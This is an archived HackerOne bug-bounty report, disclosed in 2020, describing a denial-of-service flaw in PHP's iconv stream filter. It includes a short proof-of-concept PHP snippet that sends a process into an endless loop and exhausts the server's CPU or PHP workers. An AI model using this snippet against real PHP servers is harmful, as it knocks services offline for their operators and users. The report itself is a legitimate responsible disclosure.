---
title: "DOS in stream filters"
type: raw-vuln-report
source: hackerone
program: ibb
platform_id: "505278"
url: https://hackerone.com/reports/505278
severity: high
state: closed
published: 2020-10-12
submitted: 2019-03-05
fetched_at: 2026-11-04
immutable: true
---

# DOS in stream filters

## Report Details
- **Report ID**: 505278
- **URL**: https://hackerone.com/reports/505278
- **State**: Closed
- **Severity**: high
- **Submitted**: 2019-03-05T16:55:38.672Z
- **Disclosed**: 2020-10-12T07:22:24.989Z

## Reporter
- **Username**: meitis
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: ibb

## Vulnerability Information
see bug report
https://bugs.php.net/bug.php?id=76249

as simple as
<?php
$fh = fopen('php://memory', 'rw');
fwrite($fh, "abc");
rewind($fh);
stream_filter_append($fh, 'convert.iconv.iso-10646/utf8//IGNORE', STREAM_FILTER_READ, []);
echo stream_get_contents($fh);

=> one process running in an endless loop

## Impact

DOS, process ends up in an endless loop, CPU (or available php processes or both) of affected system get easily exhausted

## Attachments
No attachments
